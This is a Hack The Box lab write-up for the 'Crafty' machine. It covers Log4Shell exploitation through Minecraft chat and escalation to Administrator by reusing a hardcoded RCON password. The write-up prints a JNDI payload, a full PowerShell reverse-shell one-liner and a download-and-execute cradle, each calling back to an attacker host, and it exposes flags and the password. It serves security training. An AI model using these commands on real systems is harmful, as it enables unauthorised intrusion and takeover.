# Crafty — Hack The Box

<p align="left">
  <img src="../assets/crafty/00-card.png" alt="Crafty HTB machine card" width="650">
</p>

| | |
|---|---|
| **Platform** | Hack The Box |
| **Difficulty** | Easy |
| **OS** | Windows |
| **Key techniques** | Log4Shell (CVE-2021-44228) via Minecraft chat, `rogue-jndi`, Minecraft Console Client offline mode, custom plugin `.jar` decompilation (CFR), hardcoded RCON credential reuse, `Start-Process -Credential` pivot |

---

## TL;DR

Crafty runs a Minecraft Java server (1.16.5) behind a promotional IIS
website. The Minecraft version is vulnerable to **Log4Shell**, and
sending the JNDI payload as an ordinary chat message — via the
Minecraft Console Client in offline mode — gets a PowerShell reverse
shell as `svc_minecraft`. The server's `plugins` folder holds a
non-standard custom plugin, `playercounter-1.0-SNAPSHOT.jar`;
decompiling it with CFR turns up a **hardcoded RCON password** in the
plugin's own source. That same password is reused as the local
**Administrator**'s password, and a `Start-Process -Credential` pivot
(needed because `Invoke-Command` silently swallows output over this
shell) lands a shell as `crafty\administrator`.

---

## Recon

```bash
nmap -p- -T4 10.129.230.193
```

![nmap full port scan — 80/tcp and 25565/tcp open](../assets/crafty/01-nmap-full.png)

Only two ports: 80 (HTTP) and 25565 (Minecraft). Port 80 serves a
Minecraft-promo "facade" website for `crafty.htb`, advertising a
`play.crafty.htb` server:

![crafty.htb landing page](../assets/crafty/00-card.png)

A version/service scan against the game port fingerprints the actual
server:

```bash
nmap -p 25565 -A -T4 10.129.230.193
```

![nmap -A on 25565 — Minecraft 1.16.5, protocol 127, Windows Server 2019](../assets/crafty/02-nmap-version.png)

**Minecraft 1.16.5 (protocol 754)**, running on what nmap guesses is
**Windows Server 2019**. Minecraft Java Edition versions 1.8 through
1.18.1 (without the `-Dlog4j2.formatMsgNoLookups=true` mitigation) are
vulnerable to **Log4Shell (CVE-2021-44228)** — 1.16.5 falls squarely
in that range, so this is worth testing immediately rather than
assuming a game server is out of scope.

---

## Foothold — Log4Shell via Minecraft chat

### Building the JNDI payload server

[`rogue-jndi`](https://github.com/veracode-research/rogue-jndi) bundles
the LDAP server and the payload generator in one tool, rather than
needing a separate LDAP reference server and HTTP class server:

```bash
git clone https://github.com/veracode-research/rogue-jndi.git
cd rogue-jndi
```

![cloning rogue-jndi](../assets/crafty/03-rogue-jndi-clone.png)

```bash
mvn package -DskipTests
```

![building RogueJndi 1.1 with Maven](../assets/crafty/04-rogue-jndi-build.png)

### Connecting as a chat client

Log4Shell on a Minecraft server fires through chat messages, so a
regular game client is enough to deliver the payload — no account or
login server access needed. [Minecraft Console
Client](https://github.com/MCCTeam/Minecraft-Console-Client) (MCC)
can join a server from the command line, but its `.ini` config gets
overwritten on every launch, so forcing offline mode has to go through
CLI arguments instead of editing the file:

![MinecraftClient.ini — Account/Password/AccountType fields MCC regenerates on every run](../assets/crafty/05-mcc-ini-offline.png)

```bash
./MinecraftClient-xxx-linux-x64 hacker - 10.129.230.193
```

A login of `hacker` with password `-` forces offline mode. Once
connected, the JNDI payload is sent as an ordinary chat message:

```
${jndi:ldap://10.10.14.76:1389/o=reference}
```

![MCC joined in offline mode, server version 1.16.5 confirmed, payload sent via chat](../assets/crafty/06-mcc-payload-sent.png)

### Triggering the callback

`rogue-jndi` is launched with an embedded PowerShell reverse-shell
command rather than `nc.exe -e`, which tends to be less reliable over
JNDI/RMI callbacks:

```bash
java -jar target/RogueJndi-1.1.jar --command "powershell -nop -c \"$client = New-Object System.Net.Sockets.TCPClient('10.10.14.76',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbackbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbackbyte,0,$sendbackbyte.Length);$stream.Flush()};$client.Close()\"" --hostname "10.10.14.76"
```

![rogue-jndi serving the LDAP reference + HTTP class, receiving the server's lookup requests](../assets/crafty/07-rogue-jndi-exploit.png)

```bash
nc -lvvp 4444
```

![reverse shell caught as crafty\svc_minecraft](../assets/crafty/08-shell-caught-svc-minecraft.png)

```
PS C:\users\svc_minecraft\Desktop> cat user.txt
1d89ee75805d89550d57b40dbb8b408a
```

![user flag](../assets/crafty/09-user-flag.png)

---

## Privilege Escalation — hardcoded RCON credential reuse

The Minecraft server's `plugins` folder holds a non-standard
`.jar`: `playercounter-1.0-SNAPSHOT.jar`. Any custom, non-default
plugin dropped into a game server's folder is worth decompiling for
hardcoded secrets, exactly like a custom `.exe` would be. SMB tends to
be flaky against this target, so exfiltration goes through the
existing shell as base64 instead:

```powershell
[Convert]::ToBase64String([IO.File]::ReadAllBytes("C:\users\svc_minecraft\server\plugins\playercounter-1.0-SNAPSHOT.jar")) > C:\windows\temp\jar.b64
type C:\windows\temp\jar.b64
```

![base64-encoding the plugin jar on the target](../assets/crafty/10-jar-base64-encode.png)

```bash
base64 -d jar.b64 > playercounter.jar
```

![decoding the base64 blob back into a jar on Kali](../assets/crafty/11-jar-base64-decode.png)

```bash
file playercounter.jar
```

![confirming it's a valid Java archive](../assets/crafty/12-jar-file-check.png)

### Decompiling with CFR

```bash
wget https://github.com/leibnitz27/cfr/releases/download/0.152/cfr-0.152.jar
```

![downloading the CFR decompiler](../assets/crafty/13-cfr-download.png)

```bash
java -jar cfr-0.152.jar playercounter.jar --outputdir decompiled/
```

![decompiling playercounter.jar with CFR](../assets/crafty/14-cfr-decompile.png)

```bash
cat decompiled/htb/crafty/playercounter/Playercounter.java
```

![decompiled source showing a hardcoded RCON constructor](../assets/crafty/15-playercounter-source-rcon-creds.png)

```java
rcon = new Rcon("127.0.0.1", 27015, "s67u84zKq8IXw".getBytes());
```

A hardcoded RCON password, `s67u84zKq8IXw`, baked directly into a
plugin that otherwise just reports the player count. Worth testing
against every local account next.

### Credential reuse → local Administrator

```powershell
net user
```

![enumerating local accounts](../assets/crafty/16-net-user.png)

The RCON password turns out to double as the local
**Administrator**'s password — a classic credential-reuse pattern
between a service-level secret and a privileged OS account.

### The pivot: Start-Process instead of Invoke-Command

Over this shell, `Invoke-Command -Credential $cred -ScriptBlock {...}`
runs without error but never returns any output — the command
executes, but the result never comes back through this particular
non-interactive channel. The workaround is a reverse shell in the
other direction: generate a PowerShell TCP reverse-shell script,

![revshells.com — PowerShell #1 generator](../assets/crafty/17-reverse-shell-generator.png)

```powershell
$SecPass = ConvertTo-SecureString 's67u84zKq8IXw' -AsPlainText -Force
$cred = New-Object System.Management.Automation.PSCredential('Administrator',$SecPass)
Start-Process -FilePath "powershell" -argumentlist "IEX(New-Object Net.WebClient).downloadString('http://10.10.14.76:8081/rev.ps1')" -Credential $cred
```

![building the PSCredential and launching rev.ps1 with Start-Process -Credential](../assets/crafty/18-start-process-credential.png)

`rev.ps1` served over a simple HTTP server:

```bash
cat rev.ps1
```

![the PowerShell reverse-shell script to be downloaded and executed](../assets/crafty/19-rev-ps1-contents.png)

```bash
nc -lvnp 9001
```

![shell caught as crafty\administrator](../assets/crafty/20-shell-caught-administrator.png)

```
PS> type C:\Users\Administrator\Desktop\root.txt
442fadbb4bc43a90f085639ed793958c
```

![root flag](../assets/crafty/21-root-flag.png)

---

## Lessons Learned

- Any Java-based game server is worth testing for Log4Shell
  automatically, not just obvious "web" targets — version strings
  (1.8–1.18.1 without the mitigation flag) are enough to flag it on
  sight.
- A non-standard `.jar` dropped into an application's plugin folder
  deserves the same treatment as a custom `.exe`: decompile it (CFR
  for Java, mirroring ILSpy for .NET) before assuming it's benign.
- Hardcoded service credentials (RCON, in this case) are a recurring
  credential-reuse vector straight to a privileged OS account — always
  test a found secret against every local account, not just the
  service it was meant for.
- `Invoke-Command` can silently fail to return output over a crude,
  non-interactive shell. `Start-Process -Credential` combined with a
  reverse-shell-in-reverse is a reliable fallback when the usual
  remoting cmdlets go quiet.
- HTB lab infrastructure can be flaky (JNDI callbacks or SMB transfers
  failing for no clear reason) — worth resetting the instance before
  spending time debugging a payload that should otherwise work.

---

## Remediation

- Upgrade Minecraft Java Edition past 1.18.1, or apply the appropriate
  Log4j JVM mitigation flag for the running version.
- Never hardcode credentials (RCON or otherwise) in application source
  — load them from a secrets store or environment variable instead.
- Never reuse a service-level credential as a privileged OS account's
  password.
- Restrict RCON to localhost-only and firewall it regardless, and
  rotate any credential that ever shipped inside a deployable artifact.

---

## Tools used

- `nmap`
- `rogue-jndi`
- Minecraft Console Client (MCC)
- CFR (Java decompiler)
- `nc`

---

**Machine:** [Hack The Box — Crafty](https://www.hackthebox.com/machines/crafty)

---

**Live version:** [read this write-up on my blog](https://debasjan.github.io/writeups/crafty/)
